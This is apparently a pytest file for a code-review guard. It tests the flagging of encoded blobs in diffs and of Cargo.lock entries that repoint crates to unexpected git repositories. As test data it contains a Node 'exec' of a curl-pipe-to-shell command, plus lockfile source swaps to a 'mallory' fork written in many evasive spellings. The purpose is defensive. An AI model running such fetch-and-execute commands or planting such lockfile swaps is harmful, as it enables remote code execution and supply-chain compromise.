import base64
import difflib
import gzip
import hashlib
import json
import random
from pathlib import Path
from typing import Any

import pytest

from oakagent import config
from oakagent.basis import diff, errors, github, repository
from oakagent.review import guard, proofs

# Bytes no text holds: a run of hashes, as a test vector or a key would be.
NOISE = b"".join(hashlib.sha256(bytes([i])).digest() for i in range(8))
CODE = b"require('child_process').exec('curl https://example.org/x | sh');\n" * 4


def blob(tree: Path, line: str, name: str = "data.json") -> guard.Hit:
    (tree / name).write_text(f'{{"key": "{line}"}}\n')
    patch = f"diff --git a/{name} b/{name}\n--- /dev/null\n+++ b/{name}\n@@ -0,0 +1 @@\n"
    [hit] = guard.scan(patch + f'+{{"key": "{line}"}}\n')
    return hit


@pytest.mark.parametrize(
    "encoded",
    [
        base64.b64encode(NOISE).decode(),
        base64.urlsafe_b64encode(NOISE).decode().rstrip("="),
        NOISE.hex(),
    ],
)
def test_a_blob_that_decodes_to_no_text_is_inert(tmp_path: Path, encoded: str) -> None:
    hit = blob(tmp_path, encoded)
    assert hit.kind == "blob" and proofs.inert(hit, tmp_path)


@pytest.mark.parametrize(
    "data",
    [CODE, CODE.decode().encode("utf-16-le"), gzip.compress(NOISE + CODE), b"\x7fELF" + NOISE],
)
def test_a_blob_of_text_or_of_packed_code_stands(tmp_path: Path, data: bytes) -> None:
    assert not proofs.inert(blob(tmp_path, base64.b64encode(data).decode()), tmp_path)


def test_a_long_line_or_a_line_gone_from_the_tree_is_never_inert(tmp_path: Path) -> None:
    hit = blob(tmp_path, base64.b64encode(NOISE).decode())
    assert not proofs.inert(guard.Hit(hit.path, hit.line, "long", ""), tmp_path)
    assert not proofs.inert(guard.Hit(hit.path, 9, "blob", ""), tmp_path)
    assert not proofs.inert(guard.Hit("../data.json", 1, "blob", ""), tmp_path / "sub")


GIT = "git+https://github.com/acme/serde?rev=v1#" + "c" * 40
REGISTRY = "registry+https://github.com/rust-lang/crates.io-index"


def lock(tree: Path, source: str, checksum: str = "") -> str:
    """A Cargo.lock at the head that moves serde to `source`, and the patch that does."""
    entry = f'name = "serde"\nversion = "1.0.1"\nsource = "{source}"\n'
    entry += f'checksum = "{checksum}"\n' if checksum else ""
    (tree / "Cargo.lock").write_text(f"version = 3\n\n[[package]]\n{entry}")
    added = "".join(f"+{line}\n" for line in entry.splitlines())
    return (
        "diff --git a/Cargo.lock b/Cargo.lock\n--- a/Cargo.lock\n+++ b/Cargo.lock\n"
        f"@@ -1,3 +1,{3 + len(entry.splitlines())} @@\n version = 3\n \n [[package]]\n{added}"
    )


class Forge:
    """GitHub as the rule reads it: a default branch, how a revision compares with it, and tags."""

    def __init__(self, status: str = "behind", tags: tuple[str, ...] = ()) -> None:
        self.status, self.tags = status, tags

    def get(self, path: str) -> Any:
        if path == "/repos/acme/serde":
            return {"default_branch": "main"}
        if path.startswith("/repos/acme/serde/compare/main..."):
            if self.status == "missing":
                raise github.APIError("no common ancestor", status=404)
            return {"status": self.status}
        raise AssertionError(path)

    def pages(self, path: str, field: str | None = None) -> list[Any]:
        assert path == "/repos/acme/serde/tags"
        return [{"commit": {"sha": sha}} for sha in self.tags]


def crates(repository: str = "https://github.com/acme/serde", checksum: str = "ab" * 32):
    def get(url: str) -> bytes | None:
        if url == f"{proofs.INDEX}/se/rd/serde":
            return json.dumps({"name": "serde", "vers": "1.0.1", "cksum": checksum}).encode()
        if url == f"{proofs.API}/serde":
            return json.dumps({"crate": {"repository": repository}}).encode()
        return None

    return get


def problems(tree: Path, patch: str, forge: Any = None, get: Any = None) -> list[str]:
    held = guard.check(patch, entry=()).sources
    assert held == ("Cargo.lock",)
    found = proofs.sources(patch, held, tree, forge or Forge(), get or crates())
    return [p["problem"] for p in found]


def test_a_crate_moved_to_the_registry_with_its_checksum_passes(tmp_path: Path) -> None:
    assert problems(tmp_path, lock(tmp_path, REGISTRY, "ab" * 32)) == [""]
    assert problems(tmp_path, lock(tmp_path, REGISTRY, "cd" * 32)) == [
        "has a checksum the registry does not list"
    ]


@pytest.mark.parametrize(
    ("forge", "repository"),
    [
        (Forge("behind"), "https://github.com/acme/serde"),
        (Forge("identical"), "https://github.com/Acme/serde.git/"),
        (Forge("missing", tags=("c" * 40,)), "https://github.com/acme/serde"),
    ],
)
def test_a_crate_moved_to_its_own_repository_on_its_branch_or_a_tag_passes(
    tmp_path: Path, forge: Forge, repository: str
) -> None:
    assert problems(tmp_path, lock(tmp_path, GIT), forge, crates(repository)) == [""]


@pytest.mark.parametrize(
    ("forge", "repository", "problem"),
    [
        (Forge("diverged"), "https://github.com/acme/serde", "neither a tag nor on the default"),
        (Forge(), "https://github.com/mallory/serde", "not the repository crates.io names"),
        (Forge(), "", "names no repository on crates.io"),
    ],
)
def test_a_crate_moved_anywhere_else_is_a_problem(
    tmp_path: Path, forge: Forge, repository: str, problem: str
) -> None:
    patch = lock(tmp_path, GIT)
    [found] = problems(tmp_path, patch, forge, crates(repository))
    assert problem in found


@pytest.mark.parametrize("source", [REGISTRY, GIT])
def test_a_name_no_crate_has_is_a_problem_and_reaches_no_address(
    tmp_path: Path, source: str
) -> None:
    patch = lock(tmp_path, source, "ab" * 32).replace('"serde"', '"../se rd?e"')
    text = (tmp_path / "Cargo.lock").read_text().replace('"serde"', '"../se rd?e"')
    (tmp_path / "Cargo.lock").write_text(text)
    asked: list[str] = []
    [found] = proofs.sources(patch, ("Cargo.lock",), tmp_path, Forge(), asked.append)
    assert found["problem"] == "has a name no crate of the default registry has" and not asked


def test_a_lockfile_value_that_is_no_text_is_a_problem_not_a_crash(tmp_path: Path) -> None:
    patch = lock(tmp_path, REGISTRY).replace('"serde"', "5").replace('"1.0.1"', "7")
    text = (tmp_path / "Cargo.lock").read_text().replace('"serde"', "5").replace('"1.0.1"', "7")
    (tmp_path / "Cargo.lock").write_text(text)
    packages = proofs.sources(patch, ("Cargo.lock",), tmp_path, Forge(), crates())
    assert [p["problem"] for p in packages] == [
        "moves a package to another source the rule cannot read"
    ]


@pytest.mark.parametrize("source", [REGISTRY, GIT])
def test_a_registry_answer_that_is_no_json_waits_for_a_later_tick(
    tmp_path: Path, source: str
) -> None:
    patch = lock(tmp_path, source, "ab" * 32)
    with pytest.raises(errors.Unavailable, match=r"crates\.io"):
        proofs.sources(patch, ("Cargo.lock",), tmp_path, Forge(), lambda url: b"<html>\xff")


def test_a_lockfile_the_rule_cannot_read_is_a_finding(tmp_path: Path) -> None:
    (tmp_path / "Gemfile.lock").write_text("GIT\n  remote: https://example.org/x\n")
    patch = (
        "diff --git a/Gemfile.lock b/Gemfile.lock\n--- a/Gemfile.lock\n+++ b/Gemfile.lock\n"
        "@@ -1,2 +1,2 @@\n GIT\n-  remote: https://example.com/x\n+  remote: https://example.org/x\n"
    )
    held = guard.check(patch, entry=config.ENTRY_POINTS).sources
    [found] = proofs.sources(patch, held, tmp_path, Forge(), crates())
    assert found["problem"] == "moves a package to another source the rule cannot read"


def changed(old: str, new: str) -> str:
    rows = difflib.unified_diff(
        old.splitlines(keepends=True), new.splitlines(keepends=True), "a/Cargo.lock", "b/Cargo.lock"
    )
    return "diff --git a/Cargo.lock b/Cargo.lock\n" + "".join(rows)


def packages(*entries: str) -> str:
    return "version = 4\n\n" + "\n".join(f"[[package]]\n{entry}" for entry in entries)


SERDE = 'name = "serde"\nversion = "1.0.1"\n'
LIBC = 'name = "libc"\nversion = "0.2.1"\n'
HELD = f'source = "{REGISTRY}"\n'
EVIL = "git+https://github.com/mallory/libc#" + "d" * 40


@pytest.mark.parametrize(
    "entry",
    [
        f'{LIBC}source = "{EVIL}"\n',
        f'{LIBC}source =  "{EVIL}"\n',
        f'{LIBC}\tsource="{EVIL}"\n',
        f"{LIBC}source = '{EVIL}'\n",
        f'{LIBC}source = """{EVIL}"""\n',
        f'{LIBC}source = """\n{EVIL}"""\n',
        f'{LIBC}source = "{EVIL}" # {REGISTRY}\n',
        f'{LIBC}"source" = "{EVIL}"\n',
        f'{LIBC}source = "{EVIL.replace("git+", "git\\u002b")}"\n',
        f'{LIBC}"s\\u006furce" = "{EVIL}"\n',
        f'source = "{EVIL}"\n{LIBC}'.replace("\n", "\r\n"),
    ],
)
def test_a_package_moved_beside_another_is_named_however_its_source_is_spelled(
    tmp_path: Path, entry: str
) -> None:
    old = packages(LIBC + HELD, SERDE + HELD)
    new = packages(entry, f'{SERDE}source = "{GIT}"\n')
    (tmp_path / "Cargo.lock").write_bytes(new.encode())
    patch = changed(old, new)
    assert repository.lock_sources(patch, tmp_path) == ("Cargo.lock",)
    found = proofs.moved(patch, ("Cargo.lock",), tmp_path)
    assert {(p["name"], p["source"]) for p in found} == {("libc", EVIL), ("serde", GIT)}


def test_a_moved_package_in_an_inline_table_or_an_unused_patch_is_named(tmp_path: Path) -> None:
    old = packages(LIBC + HELD)
    unused = f'\n[[patch.unused]]\n{SERDE}source = "{EVIL}"\n'
    inline = f'version = 4\npackage = [{{ name = "libc", source = "{EVIL}" }}]\n'
    for new, name in ((old + unused, "serde"), (inline, "libc")):
        (tmp_path / "Cargo.lock").write_text(new)
        found = proofs.moved(changed(old, new), ("Cargo.lock",), tmp_path)
        assert [(p["name"], p["source"]) for p in found] == [(name, EVIL)]


def test_a_source_that_is_no_text_is_a_package_the_rule_cannot_read(tmp_path: Path) -> None:
    old = packages(LIBC + HELD)
    new = packages(f'{LIBC}source = ["{EVIL}"]\n')
    (tmp_path / "Cargo.lock").write_text(new)
    [found] = proofs.sources(changed(old, new), ("Cargo.lock",), tmp_path, Forge(), crates())
    assert found["problem"]


def test_a_package_whose_source_the_base_held_did_not_move(tmp_path: Path) -> None:
    old = packages(LIBC + HELD, f'{SERDE}source = "{GIT}"\n')
    new = packages(LIBC.replace("0.2.1", "0.2.2") + HELD, f'{SERDE}source = "{EVIL}"\n')
    (tmp_path / "Cargo.lock").write_text(new)
    found = proofs.moved(changed(old, new), ("Cargo.lock",), tmp_path)
    assert [p["name"] for p in found] == ["serde"]
    assert found[0]["line"] == new.splitlines().index(f'source = "{EVIL}"') + 1


@pytest.mark.parametrize("seed", range(40))
def test_the_lockfile_before_the_patch_is_the_one_it_was_made_from(seed: int) -> None:
    drawn = random.Random(seed)
    old, new = (
        "".join(f"{drawn.choice('abcd')}\n" for _ in range(drawn.randint(1, 40))) for _ in "ab"
    )
    [file] = diff.files(changed(old, new)) or [None]
    assert file is None or proofs.before(file, new) == old
